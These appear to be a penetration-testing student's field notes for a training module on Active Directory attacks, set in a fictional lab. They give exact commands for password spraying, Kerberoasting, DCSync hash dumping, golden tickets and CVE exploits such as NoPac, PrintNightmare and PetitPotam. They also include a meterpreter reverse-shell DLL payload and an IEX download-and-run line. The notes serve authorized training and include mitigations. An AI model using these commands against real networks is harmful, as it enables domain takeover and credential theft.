---
title: "Active Directory Enumeration & Attacks"
description: "CPTS field notes for HTB Academy module 13, Active Directory Enumeration & Attacks: condensed concepts, exact commands and a cheat sheet."
---

## Overview
The core Windows-domain module of the path. Framed around a running Inlanefreight engagement: external recon -> file-upload foothold -> internal AD enumeration -> full chain of credential-theft and misconfiguration attacks -> child-domain -> parent-domain escalation -> cross-forest trust abuse -> hardening/auditing advice -> two full skills-assessment scenarios. Lab topology used throughout: INLANEFREIGHT.LOCAL (root), LOGISTICS.INLANEFREIGHT.LOCAL (child), FREIGHTLOGISTICS.LOCAL (separate forest, bidirectional trust). Attack hosts: MS01 (Windows) and ATTACK01 (Parrot Linux), toolkits at `C:\Tools` and `/opt`.

## Key Concepts
- **Kerberos basics**: TGT from KDC using password-derived key -> TGS from the KDC for a specific service (encrypted with *that service account's* password hash) -> present TGS to the service. The **krbtgt** account's hash signs every TGT in the domain: compromise it and you can forge tickets for anyone (Golden Ticket).
- **Kerberoasting**: any authenticated user can request a TGS for any account with an SPN: that TGS is crackable offline since it's encrypted with the service account's hash. RC4 (etype 23) is weak and crackable; AES (etype 17/18) is far stronger; `msDS-SupportedEncryptionTypes` tells you which. Rubeus `/tgtdeleg` can downgrade AES accounts to force RC4 tickets (doesn't work against Server 2019 DCs).
- **ASREPRoasting**: accounts with `DONT_REQ_PREAUTH` let anyone request an AS-REP with zero credentials: partly encrypted with the user's password hash, crackable offline.
- **LLMNR/NBT-NS poisoning**: Windows name-resolution fallback broadcasts that `Responder`/`Inveigh` answer, tricking victims into NTLMv2 auth to the attacker.
- **The "Double Hop" problem**: Kerberos tickets (unlike passwords/NTLM hashes) aren't cached for reuse across hops. WinRM/PSRemoting authentication only hands over a TGS for the *first* hop's service, not the TGT: so a second hop (e.g. querying the DC via PowerView from inside a WinRM session) silently fails with no creds in memory to reuse. Fixed with a `PSCredential` object passed explicitly to each command, or (GUI/RDP access only) `Register-PSSessionConfiguration` + a new named session that impersonates the user for every subsequent request. Unconstrained delegation on the intermediate host sidesteps the problem entirely (the TGT rides along with the TGS).
- **DCSync**: abusing `DS-Replication-Get-Changes` / `DS-Replication-Get-Changes-All` / `-In-Filtered-Set` rights to impersonate a DC and pull password hashes for any account directly from AD: no code execution on the DC needed, just the right AD rights (commonly handed to Exchange-related groups by default installs).
- **Golden Ticket / SID History abuse**: with krbtgt hash in hand, forge tickets for any (even nonexistent) user with arbitrary group memberships. Within a forest, SID History is trusted between parent/child by default (no SID Filtering): adding the parent's **Enterprise Admins** SID as an "Extra SID" on a forged child-domain ticket yields parent-domain compromise (the "ExtraSids attack"). Across *separate forests*, Kerberoasting still works if a trust allows it, and admin password reuse / foreign group membership (an account from Domain A placed in a Domain B **Domain Local group**, e.g. built-in Administrators) are the common wins.
- **ACL abuse**: misconfigured ACEs (`GenericAll`, `GenericWrite`, `WriteDACL`, `WriteOwner`, `ForceChangePassword`, `AddSelf`, `AllExtendedRights`) on users/groups/GPOs/the domain object itself let a low-priv compromise snowball: chase these chains with BloodHound or manual `Get-DomainObjectACL -ResolveGUIDs`.
- **GPO abuse**: rights over a GPO linked to an OU = arbitrary code/settings pushed to everything under that OU (new local admin, scheduled task, malicious logon script): `SharpGPOAbuse` automates this.
- **Named CVEs covered**: NoPac/SamAccountName spoofing (CVE-2021-42278/42287, rename a machine account to match a DC, get issued tickets as the DC), PrintNightmare (CVE-2021-34527/1675, print spooler RPC -> arbitrary DLL load as SYSTEM), PetitPotam (CVE-2021-36942, unauthenticated MS-EFSRPC coercion of DC->attacker NTLM auth, relayed to AD CS web enrollment for a DC certificate -> TGT -> DCSync).

## Tools & Commands
Full roster referenced across the module (who's who, from "Tools of the Trade"):
- **PowerView/SharpView**: AD object enumeration.
- **BloodHound/SharpHound/BloodHound.py**: attack-path graphing.
- **Kerbrute**: fast user enum + ASREPRoast via Kerberos pre-auth.
- **Impacket**: secretsdump, GetUserSPNs, psexec/wmiexec, ticketer, raiseChild, lookupsid...
- **Responder/Inveigh/InveighZero**: LLMNR/NBT-NS poisoning, Linux/Windows.
- **rpcinfo/rpcclient/enum4linux(-ng)**: null-session SMB/RPC enum.
- **CrackMapExec**: the Swiss-army knife, spray, enum, exec, module system.
- **Rubeus**: all things Kerberos: roast, asreproast, golden, asktgt.
- **Hashcat**: offline cracking.
- **windapsearch/ldapsearch**: LDAP enum, incl. anonymous bind.
- **smbmap/Snaffler**: share content hunting.
- **LAPSToolkit**: LAPS delegation enum.
- **Mimikatz**: dcsync, golden ticket, SID history, credential dumping.
- **mssqlclient.py/PowerUpSQL**: SQL admin abuse -> xp_cmdshell.
- **noPac.py / CVE-2021-1675.py / PetitPotam.py / ntlmrelayx.py / gettgtpkinit.py / getnthash.py**: the three bleeding-edge CVEs.
- **adidnsdump**: AD-integrated DNS zone dump over LDAP.
- **gpp-decrypt**: GPP cPassword decryption, AES key is public.
- **AD Explorer / PingCastle / Group3r / ADRecon**: auditing/reporting tools for the blue-team-facing deliverable side.

### Initial Enumeration

```
nslookup ns1.inlanefreight.com
sudo tcpdump -i ens224
sudo responder -I ens224 -A                                      # passive analysis of LLMNR/NBT-NS/MDNS
fping -asgq 172.16.5.0/23                                         # ping sweep
sudo nmap -v -A -iL hosts.txt -oN /home/user/host-enum
sudo git clone https://github.com/ropnop/kerbrute.git
make help && sudo make all                                        # build kerbrute
./kerbrute_linux_amd64 userenum -d INLANEFREIGHT.LOCAL --dc 172.16.5.5 jsmith.txt -o kerb-results   # username enumeration via Kerberos pre-auth
```

### LLMNR/NBT-NS Poisoning

```
responder -h
hashcat -m 5600 forend_ntlmv2 /usr/share/wordlists/rockyou.txt    # crack a captured NTLMv2 hash
Import-Module .\Inveigh.ps1                                        # Windows-based equivalent to Responder
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
.\Inveigh.exe
# Defensive: disable LLMNR via GPO, NBT-NS via registry (NetBT\Parameters\Interfaces) or startup script
```

### Password Spraying & Password Policies

```
crackmapexec smb 172.16.5.5 -u avazquez -p Password123 --pass-pol    # enumerate password policy with creds
rpcclient -U "" -N 172.16.5.5                                         # null session
rpcclient $> querydominfo
enum4linux -P 172.16.5.5
enum4linux-ng -P 172.16.5.5 -oA ilfreight
ldapsearch -h 172.16.5.5 -x -b "DC=INLANEFREIGHT,DC=LOCAL" -s sub "*" | grep -m 1 -B 10 pwdHistoryLength
net accounts                                                          # (on a Windows host) password policy
Import-Module .\PowerView.ps1
Get-DomainPolicy
enum4linux -U 172.16.5.5 | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]"   # user enum
rpcclient -U "" -N 172.16.5.5 -c enumdomuser
crackmapexec smb 172.16.5.5 --users
ldapsearch ... "(&(objectclass=user))" | grep sAMAccountName
./windapsearch.py --dc-ip 172.16.5.5 -u "" -U
for u in $(cat valid_users.txt);do rpcclient -U "$u%Welcome1" -c "getusername;quit" 172.16.5.5 | grep Authority; done   # rpcclient spray
kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 valid_users.txt Welcome1
sudo crackmapexec smb 172.16.5.5 -u valid_users.txt -p Password123 | grep +
sudo crackmapexec smb 172.16.5.5 -u avazquez -p Password123           # validate single creds
sudo crackmapexec smb --local-auth 172.16.5.0/24 -u administrator -H <hash>   # --local-auth = one attempt per host, avoid lockout
Import-Module .\DomainPasswordSpray.ps1
Invoke-DomainPasswordSpray -Password Welcome1 -OutFile spray_success -ErrorAction SilentlyContinue
```

### Enumerating Security Controls

```
Get-MpComputerStatus                                                  # Defender AV status
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
$ExecutionContext.SessionState.LanguageMode                           # PowerShell language mode (Full/Constrained)
Find-LAPSDelegatedGroups                                               # LAPSToolkit
Find-AdmPwdExtendedRights                                               # LAPSToolkit
Get-LAPSComputers                                                       # LAPSToolkit
```

### Credentialed Enumeration

```
xfreerdp /u:forend@inlanefreight.local /p:Klmcargo2 /v:172.16.5.25
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 --users
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 --groups
sudo crackmapexec smb 172.16.5.125 -u forend -p Klmcargo2 --loggedon-users
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 --shares
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 -M spider_plus --share Dev-share   # search a share for interesting files, JSON output
smbmap -u forend -p Klmcargo2 -d INLANEFREIGHT.LOCAL -H 172.16.5.5
smbmap -u forend -p Klmcargo2 -d INLANEFREIGHT.LOCAL -H 172.16.5.5 -R SYSVOL --dir-only
rpcclient $> queryuser 0x457                                           # query by RID
rpcclient $> enumdomusers
psexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.125
wmiexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.5
python3 windapsearch.py --dc-ip 172.16.5.5 -u inlanefreight\wley -p transporter@4 --da      # enum Domain Admins
python3 windapsearch.py --dc-ip 172.16.5.5 -u inlanefreight\wley -p transporter@4 -PU       # recursive nested-permission search
sudo bloodhound-python -u 'forend' -p 'Klmcargo2' -ns 172.16.5.5 -d inlanefreight.local -c all   # collect BloodHound data (Linux)
.\SharpHound.exe -c All                                                                       # Windows collector; upload results to BloodHound GUI (neo4j)
```

### Enumeration by Living Off the Land (PowerShell / PowerView / ActiveDirectory module)

```
Get-Module ; Get-ExecutionPolicy ; Get-ChildItem Env: ; Import-Module ActiveDirectory
Get-ADDomain
Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName
Get-ADTrust -Filter *
Get-ADGroup -Filter * | select name
Get-ADGroup -Identity "Backup Operators"; Get-ADGroupMember -Identity "Backup Operators"
Import-Module .\PowerView.ps1
Get-DomainSPNTicket / Get-Domain / Get-DomainController
Get-DomainUser / Get-DomainComputer / Get-DomainGroup / Get-DomainOU
Find-InterestingDomainAcl
Get-DomainGroupMember / Get-DomainFileServer / Get-DomainDFSShare / Get-DomainGPO / Get-DomainPolicy
Get-NetLocalGroup / Get-NetLocalGroupMember / Get-NetShare / Get-NetSession
Test-AdminAccess
Find-DomainUserLocation / Find-DomainShare / Find-InterestingDomainShareFile / Find-LocalAdminAccess
Get-DomainTrust / Get-ForestTrust / Get-DomainForeignUser / Get-DomainForeignGroupMember / Get-DomainTrustMapping
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
Get-DomainUser -SPN -Properties samaccountname,ServicePrincipalName
.\Snaffler.exe -d INLANEFREIGHT.LOCAL -s -v data                      # find interesting share data/creds
# Native/LOTL extras: wmic ntdomain/computersystem/process/useraccount/group/sysaccount; net/net1 user,group,localgroup;
# dsquery user -name *admin*; qwinsta (other logged-in users); arp -a; route print; netsh advfirewall show allprofiles;
# sc query windefend; PS v2 downgrade (powershell -version 2) evades Script Block Logging but the downgrade itself is logged (opsec caveat)
```

### Transferring Files

```
sudo python3 -m http.server 8001
"IEX(New-Object Net.WebClient).downloadString('http://172.16.5.222/SharpHound.exe')"
impacket-smbserver -ip 172.16.5.x -smb2support -username user -password password shared /home/user
```

### Kerberoasting

```
sudo python3 -m pip install .                                          # install Impacket
GetUserSPNs.py -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/mholliday                       # list SPN accounts
GetUserSPNs.py ... -request                                                          # request ALL TGS tickets for offline cracking
GetUserSPNs.py ... -request-user sqldev -outputfile sqldev_tgs                       # target one account
hashcat -m 13100 sqldev_tgs /usr/share/wordlists/rockyou.txt --force
setspn.exe -Q */*                                                                     # SPN enum (native Windows)
Import-Module .\PowerView.ps1; Get-DomainUser * -spn | select samaccountname
Get-DomainUser -Identity sqldev | Get-DomainSPNTicket -Format Hashcat
Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\ilfreight_tgs.csv -NoTypeInformation
.\Rubeus.exe kerberoast /stats
.\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap                           # target admin-equivalent SPN accounts
.\Rubeus.exe kerberoast /user:testspn /nowrap
Get-DomainUser testspn -Properties samaccountname,serviceprincipalname,msds-supportedencryptiontypes   # check RC4 vs AES
hashcat -m 13100 rc4_to_crack /usr/share/wordlists/rockyou.txt
# Mimikatz-based extraction (base64 kirbi -> John format for AES-encrypted tickets):
mimikatz # base64 /out:true
mimikatz # kerberos::list /export
echo "<base64 blob>" | tr -d '\n' | base64 -d > sqldev.kirbi
python2.7 kirbi2john.py sqldev.kirbi
sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$\*\1\*\$\2/' crack_file > sqldev_tgs_hashcat
hashcat -m 13100 sqldev_tgs_hashcat /usr/share/wordlists/rockyou.txt
# Cross-forest Kerberoasting: GetUserSPNs.py -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley
#                              Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap
```

### ACL Enumeration & Tactics

```
Find-InterestingDomainAcl
Import-Module .\PowerView.ps1; $sid = Convert-NameToSid wley
Get-DomainObjectACL -Identity * | ? {$_.SecurityIdentifier -eq $sid}
Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}    # resolve GUIDs to readable rights
Get-ADUser -Filter * | Select-Object -ExpandProperty SamAccountName > ad_users.txt
foreach($line in [System.IO.File]::ReadLines("ad_users.txt")) {get-acl "AD:\$((Get-ADUser $line).DistinguishedName)"}   # bulk ACL pull
$SecPassword = ConvertTo-SecureString '<password>' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential(...)
Set-DomainUserPassword -Identity damundsen -AccountPassword $damundsenPassword -Credential $Cred -Verbose   # abuse ForceChangePassword right
Get-ADGroup -Identity "Help Desk Level 1" -Properties * | Select -ExpandProperty Members
Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'damundsen' -Credential $Cred2 -Verbose        # abuse WriteMembers/GenericWrite right
Set-DomainObject -Credential $Cred2 -Identity adunn -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose   # abuse GenericAll -> fake SPN -> Kerberoast
Set-DomainObject -Credential $Cred2 -Identity adunn -Clear serviceprincipalname -Verbose                    # cleanup the fake SPN (BEFORE removing group membership!)
Remove-DomainGroupMember -Identity "Help Desk Level 1" -Members 'damundsen' -Credential $Cred2 -Verbose      # cleanup group membership (AFTER, or you lose the rights to undo the SPN)
ConvertFrom-SddlString                                                                                       # decode a raw SDDL string (detection: Event ID 5136)
```

### DCSync

```
Get-DomainUser -Identity adunn | select samaccountname,objectsid,memberof,useraccountcontrol | fl
$sid = "<user-sid>"; Get-ObjectAcl "DC=inlanefreight,DC=local" -ResolveGUIDs | ? {$_.SecurityIdentifier -eq $sid}  # confirm DCSync rights
secretsdump.py -outputfile inlanefreight_hashes -just-dc INLANEFREIGHT/adunn@172.16.5.5 -use-vss
secretsdump.py ... -just-dc-ntlm / -just-dc-user <user> / -pwd-last-set / -history / -user-status   # flag variants
mimikatz # lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /user:INLANEFREIGHT\administrator
# Reversible encryption (rare): a password stored with AllowReversiblePasswordEncryption shows up in cleartext in secretsdump output
runas.exe /netonly /user:INLANEFREIGHT\adunn powershell.exe                                        # spawn a session as adunn before running Mimikatz DCSync
```

### Privileged Access (lateral movement with valid creds)

```
Get-NetLocalGroupMember -ComputerName ACADEMY-EA-MS01 -GroupName "Remote Desktop Users"
Get-NetLocalGroupMember -ComputerName ACADEMY-EA-MS01 -GroupName "Remote Management Users"
$password = ConvertTo-SecureString "Klmcargo2" -AsPlainText -Force
$cred = new-object System.Management.Automation.PSCredential ("INLANEFREIGHT\forend", $password)
Enter-PSSession -ComputerName ACADEMY-EA-DB01 -Credential $cred
evil-winrm -i 10.129.201.234 -u forend
Import-Module .\PowerUpSQL.ps1
Get-SQLInstanceDomain
Get-SQLQuery -Verbose -Instance "172.16.5.150,1433" -username "inlanefreight\damundsen" -password "..." -query 'Select @@version'
mssqlclient.py INLANEFREIGHT/DAMUNDSEN@172.16.5.150 -windows-auth
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami /priv
# BloodHound edges to check directly: CanRDP, CanPSRemote, SQLAdmin
# Cypher for WinRM access: MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) MATCH p2=(u1)-[:CanPSRemote*1..]->(c:Computer) RETURN p2
# Cypher for SQL admin: swap CanPSRemote for SQLAdmin
```

### Kerberos "Double Hop" Workarounds

```
klist                                                                                                # check cached tickets inside a WinRM session
$Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\backupadm', $SecPassword)
Get-DomainUser -spn -Credential $Cred | select samaccountname                                        # pass creds explicitly to every PowerView call
Register-PSSessionConfiguration -Name backupadmsess -RunAsCredential inlanefreight\backupadm         # GUI/RDP only; needs WinRM restart after
Enter-PSSession -ComputerName DEV01 -Credential INLANEFREIGHT\backupadm -ConfigurationName backupadmsess
```

### NoPac (CVE-2021-42278 / CVE-2021-42287, Sam_The_Admin)

```
sudo git clone https://github.com/Ridter/noPac.git
sudo python3 scanner.py inlanefreight.local/forend:Klmcargo2 -dc-ip 172.16.5.5 -use-ldap   # check vulnerability + ms-DS-MachineAccountQuota
sudo python3 noPac.py INLANEFREIGHT.LOCAL/forend:Klmcargo2 -dc-ip 172.16.5.5 -dc-host ACADEMY-EA-DC01 -shell --impersonate administrator -use-ldap   # SYSTEM shell (smbexec-based, noisy/AV-visible)
sudo python3 noPac.py ... -dump -just-dc-user INLANEFREIGHT/administrator                   # DCSync via noPac
# Mitigation: set ms-DS-MachineAccountQuota to 0 (also blocks RBCD setup)
```

### PrintNightmare (CVE-2021-1675 / CVE-2021-34527)

```
git clone https://github.com/cube0x0/CVE-2021-1675.git
pip3 uninstall impacket; git clone https://github.com/cube0x0/impacket; cd impacket; python3 ./setup.py install   # exploit-specific Impacket fork required
rpcdump.py @172.16.5.5 | egrep 'MS-RPRN|MS-PAR'                                               # confirm print spooler RPC exposed
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.129.202.111 LPORT=8080 -f dll > backupscript.dll
sudo smbserver.py -smb2support CompData /path/to/backupscript.dll
# start msf multi/handler matching the payload first
sudo python3 CVE-2021-1675.py inlanefreight.local/<user>:<pass>@172.16.5.5 '\\10.129.202.111\CompData\backupscript.dll'
```

### PetitPotam (MS-EFSRPC forced authentication -> AD CS relay)

```
sudo ntlmrelayx.py -debug -smb2support --target http://ACADEMY-EA-CA01.INLANEFREIGHT.LOCAL/certsrv/certfnsh.asp --adcs --template DomainController
git clone https://github.com/topotam/PetitPotam.git
python3 PetitPotam.py <attack-host-ip> <target-dc-ip>                                         # force the DC to authenticate to you (EfsRpcOpenFileRaw)
# Alt triggers: Mimikatz misc::efs /server:<DC> /connect:<attacker>, or Invoke-PetitPotam.ps1
python3 /opt/PKINITtools/gettgtpkinit.py INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01\$ -pfx-base64 <cert> dc01.ccache   # cert -> TGT
export KRB5CCNAME=dc01.ccache
secretsdump.py -just-dc-user INLANEFREIGHT/administrator -k -no-pass "ACADEMY-EA-DC01$"@ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL   # DCSync using the TGT
python /opt/PKINITtools/getnthash.py -key <as-rep-enc-key> INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01$   # recover the DC machine account's NT hash via Kerberos U2U
.\Rubeus.exe asktgt /user:ACADEMY-EA-DC01$ /certificate:<base64> /ptt                           # Windows-side pass-the-ticket using the cert
mimikatz # lsadump::dcsync /user:inlanefreight\krbtgt
# Mitigation: patch CVE-2021-36942, Extended Protection for Authentication + Require SSL on CA web enrollment, disable NTLM on DCs/AD CS
```

### Miscellaneous Misconfigurations

```
Import-Module .\SecurityAssessment.ps1
Get-SpoolStatus -ComputerName ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL                              # check for Printer Bug / PrintNightmare exposure
adidnsdump -u inlanefreight\forend ldap://172.16.5.5                                           # dump AD-integrated DNS zone over LDAP
adidnsdump -u inlanefreight\forend ldap://172.16.5.5 -r                                        # resolve unknown records to find "hidden" hosts
Get-DomainUser * | Select-Object samaccountname,description                                     # descriptions often contain leftover creds/notes
Get-DomainUser -UACFilter PASSWD_NOTREQD | Select-Object samaccountname,useraccountcontrol       # accounts allowed blank passwords
ls \\academy-ea-dc01\SYSVOL\INLANEFREIGHT.LOCAL\scripts                                         # SYSVOL logon scripts (common creds leak point)
# Exchange: "Exchange Windows Permissions" group can WriteDACL the domain object -> grant self DCSync; "Organization Management" = Exchange's Domain Admins
# PrivExchange: any mailbox user can force Exchange (SYSTEM, over-privileged pre-2019 CU) to auth to attacker host -> relay to LDAP -> DCSync
# Printer Bug: MS-RPRN RpcOpenPrinter/RpcRemoteFindFirstPrinterChangeNotificationEx forces spooler (SYSTEM) to auth to attacker -> relay to LDAP for DCSync rights or RBCD
# MS14-068: forged PAC accepted as legit by old/unpatched KDCs -> fake Domain Admin membership (patching is the only fix; see HTB box Mantis)
# LDAP creds sniffing: apps/printers with LDAP test-connection features can be pointed at attacker IP + nc listener on 389 to catch cleartext creds
```

### Group Policy Enumeration & Attacks

```
gpp-decrypt <encrypted-cpassword>                                                                # decrypt a Group Policy Preference password (cPassword; AES key is public, MS14-025)
crackmapexec smb -L | grep gpp                                                                  # list GPP-related CME modules
crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 -M gpp_autologin                              # find GPP-stored autologon creds (Registry.xml, never patched/blocked)
Get-DomainGPO | select displayname
Get-GPO -All | Select DisplayName
$sid = Convert-NameToSid "Domain Users"
Get-DomainGPO | Get-ObjectAcl | ?{$_.SecurityIdentifier -eq $sid}                                # find GPOs a broad group can modify
Get-GPO -Guid <guid>                                                                              # resolve GPO GUID (from ACL/BloodHound) to a display name
# SharpGPOAbuse: add local admin / immediate scheduled task / malicious startup script to hosts under a controllable GPO's linked OU -- target narrowly, never blast a 1000-computer OU
```

### ASREPRoasting

```
Get-DomainUser -PreauthNotRequired | select samaccountname,userprincipalname,useraccountcontrol | fl   # find DONT_REQ_PREAUTH accounts
.\Rubeus.exe asreproast /user:mmorgan /nowrap /format:hashcat
hashcat -m 18200 ilfreight_asrep /usr/share/wordlists/rockyou.txt
kerbrute userenum -d inlanefreight.local --dc 172.16.5.5 /opt/jsmith.txt                          # kerbrute also flags ASREP-roastable users automatically
GetNPUsers.py INLANEFREIGHT.LOCAL/ -dc-ip 172.16.5.5 -no-pass -usersfile valid_ad_users           # Impacket equivalent, bulk against a user list
```

### Domain Trusts Primer

```
Import-Module activedirectory; Get-ADTrust -Filter *
Import-Module .\PowerView.ps1
Get-DomainTrust / Get-DomainTrustMapping
Get-DomainUser -Domain LOGISTICS.INLANEFREIGHT.LOCAL | select SamAccountName
netdom query /domain:inlanefreight.local trust
netdom query /domain:inlanefreight.local dc
netdom query /domain:inlanefreight.local workstation
# BloodHound pre-built query: "Map Domain Trusts"
```

### Trust Relationships - Child > Parent (Windows, ExtraSids/Golden Ticket)

```
mimikatz # lsadump::dcsync /user:LOGISTICS\krbtgt                                                # get child domain's krbtgt hash (after compromising the child DA)
Get-DomainSID
Get-DomainGroup -Domain INLANEFREIGHT.LOCAL -Identity "Enterprise Admins" | select distinguishedname,objectsid
ls \\academy-ea-dc01.inlanefreight.local\c$                                                       # confirm no access yet (baseline, should be denied)
mimikatz # kerberos::golden /user:hacker /domain:LOGISTICS.INLANEFREIGHT.LOCAL /sid:<child-sid> /krbtgt:<krbtgt-hash> /sids:<parent-enterprise-admins-sid> /ptt
.\Rubeus.exe golden /rc4:<krbtgt-hash> /domain:LOGISTICS.INLANEFREIGHT.LOCAL /sid:<child-sid> /sids:<parent-ea-sid> /user:hacker /ptt
klist                                                                                              # confirm forged ticket in memory
mimikatz # lsadump::dcsync /user:INLANEFREIGHT\lab_adm                                            # confirm parent-domain DCSync now works
```

### Trust Relationships - Child > Parent (Linux)

```
secretsdump.py logistics.inlanefreight.local/htb-student_adm@172.16.5.240 -just-dc-user LOGISTICS/krbtgt
lookupsid.py logistics.inlanefreight.local/htb-student_adm@172.16.5.240                           # SID brute forcing
lookupsid.py ... | grep "Domain SID"
lookupsid.py ... | grep -B12 "Enterprise Admins"                                                  # grab the parent domain's SID + Enterprise Admins RID
ticketer.py -nthash <krbtgt-hash> -domain LOGISTICS.INLANEFREIGHT.LOCAL -domain-sid <child-sid> -extra-sid <parent-enterprise-admins-sid> hacker
export KRB5CCNAME=hacker.ccache
psexec.py LOGISTICS.INLANEFREIGHT.LOCAL/hacker@academy-ea-dc01.inlanefreight.local -k -no-pass -target-ip 172.16.5.5
raiseChild.py -target-exec 172.16.5.5 LOGISTICS.INLANEFREIGHT.LOCAL/htb-student_adm                # Impacket's full automated child->parent escalation (understand the manual steps before trusting this on a client engagement)
```

### Trust Relationships - Cross-Forest (bidirectional forest trust)

```
Get-DomainUser -SPN -Domain FREIGHTLOGISTICS.LOCAL | select SamAccountName
Get-DomainUser -Domain FREIGHTLOGISTICS.LOCAL -Identity mssqlsvc | select samaccountname,memberof
.\Rubeus.exe kerberoast /domain:FREIGHTLOGISTICS.LOCAL /user:mssqlsvc /nowrap
Get-DomainForeignGroupMember -Domain FREIGHTLOGISTICS.LOCAL                                       # find Domain Local group members from outside the forest
Convert-SidToName <sid>
Enter-PSSession -ComputerName ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -Credential INLANEFREIGHT\administrator
GetUserSPNs.py -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley
bloodhound-python -d INLANEFREIGHT.LOCAL -dc ACADEMY-EA-DC01 -c All -u forend -p Klmcargo2        # run once per domain/forest (edit /etc/resolv.conf to point at each DC first)
zip -r ilfreight_bh.zip *.json                                                                     # package BloodHound collection for upload to the GUI
# "Users with Foreign Domain Group Membership" pre-built BloodHound query (needs both domains' data ingested)
```

### Auditing / Hardening-Facing Tools

```
# AD Explorer (Sysinternals): File > Create Snapshot -- offline browsable AD DB snapshot, before/after comparison
PingCastle.exe --help
PingCastle.exe                                                                                    # interactive TUI; option 1 = healthcheck (CMMI-based maturity score + report)
group3r.exe -f report.log                                                                          # or -s for stdout; audits GPO settings for vulns, run from a domain-joined host
.\ADRecon.ps1                                                                                       # one-shot bulk collector -> HTML+CSV report (needs Excel for auto-render, or -GenExcel later)
```

## Enumeration
Unauthenticated: null sessions (`rpcclient`/`enum4linux`), LLMNR/NBT-NS poisoning, Kerberos pre-auth username enumeration (`kerbrute`), anonymous LDAP bind. Authenticated: PowerView/ActiveDirectory module/BloodHound to map users, groups, computers, ACLs, GPOs, and trusts. BloodHound is the single most valuable tool once any domain creds exist: always run it first, even against a low-priv account.

## Exploitation / Technique Walkthrough
Standard engagement chain, as run start-to-finish across the module's two skills assessments: external recon -> initial foothold (file upload web shell, or LLMNR poison/anonymous enum internally) -> valid low-priv creds -> BloodHound/PowerView enumeration -> identify Kerberoastable/ASREPRoastable accounts or abusable ACLs -> crack/abuse to escalate -> check remote-access rights (RDP/WinRM/SQLAdmin) and the Double Hop problem when pivoting via WinRM -> DCSync or Golden Ticket for full domain compromise -> (child domain) ExtraSids attack to reach the parent -> (separate forest) cross-forest Kerberoasting / foreign group membership / password reuse.

## Privilege Escalation Notes
This module IS largely privilege escalation within AD: Kerberoasting/ASREPRoasting (crack a service/user account), ACL abuse (misconfigured rights chains), DCSync (full hash dump once replication rights obtained), Golden Tickets + SID History (persistent forged, cross-domain access), NoPac/PrintNightmare/PetitPotam (direct-to-SYSTEM/DC-compromise CVEs, often from a bare low-priv domain account), GPO abuse (OU-wide code execution), Exchange group memberships and the Printer Bug (default over-privileged service accounts coerced into relayable auth).

## Cheat Sheet / Quick Reference
- Any domain creds, no matter how low-priv -> run BloodHound immediately; it's the fastest way to see the actual attack path.
- Always check for Kerberoastable (`-SPN`) and ASREPRoastable (`-PreauthNotRequired`) accounts early: often instant wins.
- `crackmapexec`/`netexec` is the single most multi-purpose tool across this whole module (spraying, enum, exec, hash dumping, GPP modules).
- DCSync rights are a target in themselves: check who holds `DS-Replication-Get-Changes-All` before assuming you need full DC code execution; Exchange-related groups are a common unexpected holder.
- Hit a wall in WinRM when chaining to the DC? Check `klist` first: it's almost always the Double Hop problem, not a permissions issue.
- Domain Admin in a child domain is (almost) always Enterprise Admin in the forest root via the ExtraSids attack: don't stop at the child domain.
- Bidirectional forest trust = free second attack surface: cross-forest Kerberoast, check `Get-DomainForeignGroupMember`, and always test password/account-name reuse between the two domains' privileged accounts.

## Related HTB Machines / Labs
- Module's own extensive Skills Assessments (two full AD environments: external file-upload foothold -> DA, and internal-only foothold -> DA) are the primary practice ground.
- Named boxes referenced for further practice: Forest, Active, Reel, Mantis (MS14-068), Blackfield, Monteverde.
- Pro Labs: Dante (intro AD exposure), Offshore (advanced AD).

## Gotchas & Lessons Learned
- Password spraying against AD risks account lockout: always confirm the lockout threshold/policy first and use spray-safe options (e.g. `--local-auth` or one-attempt-per-host patterns); one spray per lockout observation window.
- Golden Ticket / DCSync / credential-theft techniques are heavily monitored in real environments (Defender for Identity, SIEM alerting on replication requests from non-DC hosts, Event IDs 4697/7045/4768/5136): high-noise, high-impact actions requiring clear authorization and careful documentation.
- Exploit-specific forks of Impacket (e.g. cube0x0's for PrintNightmare) can conflict with the standard pip-installed Impacket: isolate in a venv or be ready to reinstall the standard version afterward.
- ACL-abuse cleanup order matters: remove a fake SPN *before* removing the group membership that granted the rights to remove it, or you lock yourself out of your own cleanup.
- smbexec-style shells (NoPac, etc.) need exact paths (no `cd`) and are loud under AV/EDR: a "Careful what you execute" semi-interactive shell, not a full TTY.
